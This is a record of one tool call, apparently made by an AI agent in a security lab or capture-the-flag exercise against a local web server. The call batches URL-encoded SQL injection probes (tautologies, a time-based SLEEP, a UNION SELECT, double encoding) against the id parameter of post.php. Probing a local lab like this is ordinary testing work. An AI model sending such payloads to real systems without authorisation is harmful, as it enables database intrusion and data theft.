# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, URL编码SQL注入payload+POST表单注入测试","directly_call_identifier":"sqli_url_encoded_and_post_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32798","concurrent":8,"delay-seconds":0,"https":"no","max-body-size":2048,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_SEtN|\u003e\n/post.php?id=EternalBlue%27%20OR%201%3D1--\n/post.php?id=EternalBlue%27%20OR%20%271%27%3D%271\n/post.php?id=EternalBlue%27%3B%20SLEEP(3)--\n/post.php?id=1%20UNION%20SELECT%201,2,3\n/post.php?id=EternalBlue%2527%20OR%201%3D1--\n/post.php?id=EternalBlue.sleep(3)\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%271\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%272\n\u003c|TOOL_PARAM_paths_END_SEtN|\u003e","redirect-times":0,"timeout":10}}
```

